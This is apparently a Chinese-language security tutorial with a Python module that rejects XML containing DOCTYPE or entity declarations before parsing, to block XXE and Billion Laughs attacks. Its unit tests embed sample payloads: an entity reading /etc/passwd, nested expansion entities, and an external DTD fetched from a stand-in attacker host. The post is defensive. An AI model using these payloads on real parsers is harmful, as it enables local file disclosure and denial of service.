---
title: "XML 解析前先拒绝 DOCTYPE 与实体声明：防 XXE 与实体炸弹"
date: 2027-04-29
category: security
tags: [security, xml, xxe, python]
difficulty: intermediate
reading_time: 8
python_version: "3.11+"
dependencies: []
series: "Daily-Tech-Share"
---

# XML 解析前先拒绝 DOCTYPE 与实体声明：防 XXE 与实体炸弹

## 真实痛点

解析用户上传的 XML 时，最经典的两类攻击是 XXE（XML External Entity，CWE-611）和实体扩展炸弹（Billion Laughs）。前者用 `<!ENTITY xxe SYSTEM "file:///etc/passwd">` 让解析器读取本地文件并拼进结果，后者用嵌套实体把几 KB 的文档膨胀成几 GB 内存。Python 标准库 `xml.etree.ElementTree` 本身不解析外部实体，但不同解析器的行为不一致，而且实体扩展仍可能消耗大量资源。稳妥的做法是：解析之前先扫描文本，发现 `<!DOCTYPE` 或 `<!ENTITY` 声明直接拒绝——正常的数据交换 XML 几乎不需要 DTD。

## 核心原理

- **`scan_xml_dangerous(text)`**：
  - 先用正则把 `<!-- ... -->` 注释替换成等长空格（保持位置索引不变），这样注释里提到的 `<!DOCTYPE` 示例不会误报；
  - 再按大小写不敏感搜索三类模式：`<!DOCTYPE\b` → `doctype`、`<!ENTITY\b` → `entity_declaration`、`(SYSTEM|PUBLIC)\s*["']` → `external_identifier`；
  - 每个命中返回 `{"kind", "index", "line", "snippet"}`（`line` 从 1 开始、`snippet` 取 40 个字符），按位置排序；
  - 返回 `{"safe": bool, "findings": [...]}`。
- **`parse_xml_safely(text)`**：
  - 先调用 `scan_xml_dangerous`，有任何命中抛 `XmlSecurityError`（消息里列出命中的类别）；
  - 通过后用 `xml.etree.ElementTree.fromstring` 解析，`ET.ParseError` 包装成 `XmlSecurityError` 抛出；
  - 返回根 `Element`。
- 普通实体引用（`&amp;`、`&lt;`、`&gt;`）不是声明，不会误报；文本里的 `system settings` 没有引号，也不会触发 `external_identifier`。

## 完整可运行代码

保存为 `xml_xxe_guard.py`，要求 Python 3.11+，只使用标准库。测试覆盖普通 XML 安全与解析、`DOCTYPE` 检测、经典 XXE 三类命中并被解析器拒绝、Billion Laughs 多个实体声明计数、参数实体、 小写 `doctype`、注释内 `DOCTYPE` 忽略、注释后 `DOCTYPE` 仍检测且行号正确、多行行号、snippet 内容、普通实体引用安全、命名空间解析、非法 XML 包装为 `XmlSecurityError`、findings 按位置排序，以及无引号的 `system` 关键词不误报。

~~~bash
python -m unittest -v xml_xxe_guard
~~~

完整代码如下：

~~~python
"""Reject XML containing DOCTYPE or entity declarations before parsing."""

from __future__ import annotations

import re
import xml.etree.ElementTree as ET

DOCTYPE_RE = re.compile(r"<!DOCTYPE\b", re.IGNORECASE)
ENTITY_RE = re.compile(r"<!ENTITY\b", re.IGNORECASE)
EXTERNAL_RE = re.compile(r"\b(?:SYSTEM|PUBLIC)\b\s*[\"']", re.IGNORECASE)
COMMENT_RE = re.compile(r"<!--.*?-->", re.DOTALL)


class XmlSecurityError(ValueError):
    pass


def _blank_comments(text: str) -> str:
    return COMMENT_RE.sub(lambda match: " " * len(match.group(0)), text)


def _line_of(text: str, index: int) -> int:
    return text.count("\n", 0, index) + 1


def scan_xml_dangerous(text: str) -> dict:
    cleaned = _blank_comments(text)
    findings: list[dict] = []
    patterns = (
        ("doctype", DOCTYPE_RE),
        ("entity_declaration", ENTITY_RE),
        ("external_identifier", EXTERNAL_RE),
    )
    for kind, pattern in patterns:
        for match in pattern.finditer(cleaned):
            findings.append(
                {
                    "kind": kind,
                    "index": match.start(),
                    "line": _line_of(cleaned, match.start()),
                    "snippet": cleaned[match.start():match.start() + 40].strip(),
                }
            )
    findings.sort(key=lambda finding: finding["index"])
    return {"safe": not findings, "findings": findings}


def parse_xml_safely(text: str) -> ET.Element:
    result = scan_xml_dangerous(text)
    if not result["safe"]:
        kinds = ", ".join(sorted({finding["kind"] for finding in result["findings"]}))
        raise XmlSecurityError(f"refusing XML with dangerous declarations: {kinds}")
    try:
        return ET.fromstring(text)
    except ET.ParseError as exc:
        raise XmlSecurityError(f"invalid XML: {exc}") from exc


if __name__ == "__main__":
    import unittest

    class XmlXxeGuardTests(unittest.TestCase):
        def test_plain_xml_is_safe(self):
            text = "<root><item id='1'>hello &amp; bye</item></root>"
            result = scan_xml_dangerous(text)
            self.assertTrue(result["safe"])
            self.assertEqual(result["findings"], [])

        def test_parse_plain_xml(self):
            root = parse_xml_safely("<root><item>value</item></root>")
            self.assertEqual(root.tag, "root")
            self.assertEqual(root[0].text, "value")

        def test_doctype_detected(self):
            text = "<!DOCTYPE note SYSTEM 'note.dtd'><note/>"
            result = scan_xml_dangerous(text)
            self.assertFalse(result["safe"])
            kinds = [finding["kind"] for finding in result["findings"]]
            self.assertIn("doctype", kinds)
            self.assertIn("external_identifier", kinds)

        def test_classic_xxe_detected(self):
            text = (
                "<!DOCTYPE foo [\n"
                "  <!ENTITY xxe SYSTEM \"file:///etc/passwd\">\n"
                "]>\n"
                "<foo>&xxe;</foo>"
            )
            result = scan_xml_dangerous(text)
            kinds = {finding["kind"] for finding in result["findings"]}
            self.assertEqual(kinds, {"doctype", "entity_declaration", "external_identifier"})
            with self.assertRaises(XmlSecurityError):
                parse_xml_safely(text)

        def test_billion_laughs_entity_detected(self):
            text = (
                "<!DOCTYPE lolz [\n"
                "  <!ENTITY lol \"lol\">\n"
                "  <!ENTITY lol2 \"&lol;&lol;&lol;\">\n"
                "]>\n<lolz>&lol2;</lolz>"
            )
            kinds = [finding["kind"] for finding in scan_xml_dangerous(text)["findings"]]
            self.assertEqual(kinds.count("entity_declaration"), 2)

        def test_parameter_entity_detected(self):
            text = "<!DOCTYPE doc [<!ENTITY % ext SYSTEM \"http://evil.example/ext.dtd\"> %ext;]><doc/>"
            kinds = [finding["kind"] for finding in scan_xml_dangerous(text)["findings"]]
            self.assertIn("entity_declaration", kinds)
            self.assertIn("external_identifier", kinds)

        def test_lowercase_doctype_detected(self):
            result = scan_xml_dangerous("<!doctype note><note/>")
            self.assertFalse(result["safe"])
            self.assertEqual(result["findings"][0]["kind"], "doctype")

        def test_doctype_inside_comment_is_ignored(self):
            text = "<!-- example: <!DOCTYPE note SYSTEM 'note.dtd'> --><note/>"
            result = scan_xml_dangerous(text)
            self.assertTrue(result["safe"], result["findings"])

        def test_doctype_after_comment_is_still_detected(self):
            text = "<!-- comment -->\n<!DOCTYPE note><note/>"
            result = scan_xml_dangerous(text)
            self.assertEqual(result["findings"][0]["kind"], "doctype")
            self.assertEqual(result["findings"][0]["line"], 2)

        def test_line_numbers(self):
            text = "<root>\n  <a/>\n</root>\n<!DOCTYPE root>"
            finding = scan_xml_dangerous(text)["findings"][0]
            self.assertEqual(finding["line"], 4)

        def test_snippet_contains_declaration(self):
            finding = scan_xml_dangerous("<!DOCTYPE foo>")["findings"][0]
            self.assertIn("<!DOCTYPE", finding["snippet"])

        def test_entity_references_without_declarations_are_safe(self):
            text = "<root>&amp;&lt;&gt;</root>"
            self.assertTrue(scan_xml_dangerous(text)["safe"])
            root = parse_xml_safely(text)
            self.assertEqual(root.text, "&<>")

        def test_namespaces_parse(self):
            text = '<root xmlns:ns="urn:example"><ns:item>1</ns:item></root>'
            root = parse_xml_safely(text)
            self.assertEqual(root.tag, "root")
            self.assertEqual(root[0].tag, "{urn:example}item")

        def test_invalid_xml_raises_security_error(self):
            with self.assertRaises(XmlSecurityError):
                parse_xml_safely("<root><unclosed></root>")

        def test_doctype_refused_by_parser(self):
            with self.assertRaises(XmlSecurityError) as ctx:
                parse_xml_safely("<!DOCTYPE note><note/>")
            self.assertIn("doctype", str(ctx.exception))

        def test_findings_sorted_by_position(self):
            text = "<!DOCTYPE a [<!ENTITY b SYSTEM \"x\">]><a/>"
            indexes = [finding["index"] for finding in scan_xml_dangerous(text)["findings"]]
            self.assertEqual(indexes, sorted(indexes))

        def test_system_keyword_without_quotes_not_flagged(self):
            text = "<root>system settings</root>"
            self.assertTrue(scan_xml_dangerous(text)["safe"])

    unittest.main()
~~~

## 工程思考

「直接拒绝 DOCTYPE」是最省心的策略：绝大多数 API、配置文件和 RSS/Atom 都不需要 DTD。如果业务确实需要校验 XML 结构，应该用 XSD 而不是 DTD，并且同样关闭外部实体加载。不同语言与解析器的默认行为差异很大（有的默认解析外部实体，有的默认不解析但支持实体扩展），所以**在入口处统一预检**比依赖某个解析器的默认安全设置更可靠。

本项目用标准库做轻量预检；生产环境更推荐直接使用 `defusedxml`，它覆盖了 `ElementTree`、`minidom`、`sax`、`expat` 等多个入口并内置实体扩展与 DTD 防护。另外别只拦 XML：JSON、YAML 的解析也有各自的资源耗尽风险，应配合体积与嵌套深度限制（见「接收不可信 JSON 前先限制体积和嵌套深度」）。

## 升级方向

可以支持限制 XML 体积与嵌套深度、检测 XInclude、把预检结果接入上传接口的审计日志、输出命中的字节偏移方便定位，以及在拒绝时返回稳定的错误码而不是堆栈。

## 参考资料

- [OWASP: XML External Entity (XXE) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [Python xml.etree.ElementTree — The ElementTree XML API](https://docs.python.org/3/library/xml.etree.elementtree.html)
- [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html)
- [defusedxml on PyPI](https://pypi.org/project/defusedxml/)
